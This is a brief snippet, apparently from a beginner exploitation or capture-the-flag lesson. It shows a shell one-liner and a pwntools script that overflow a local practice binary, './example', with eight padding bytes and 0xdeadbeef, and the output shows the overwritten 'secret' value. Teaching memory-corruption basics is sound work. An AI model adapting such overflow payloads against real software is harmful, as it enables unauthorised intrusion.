$ python3 -c 'import sys; sys.stdout.buffer.write(b"A"*8 + b"\xef\xbe\xad\xde" + b"\n")' | ./example
secret = 0xdeadbeef

from pwn import *
payload = b"A" * 8 + p32(0xdeadbeef)   # p32 → b'\xef\xbe\xad\xde'
p = process("./example")
p.sendline(payload)
print(p.recvall().decode())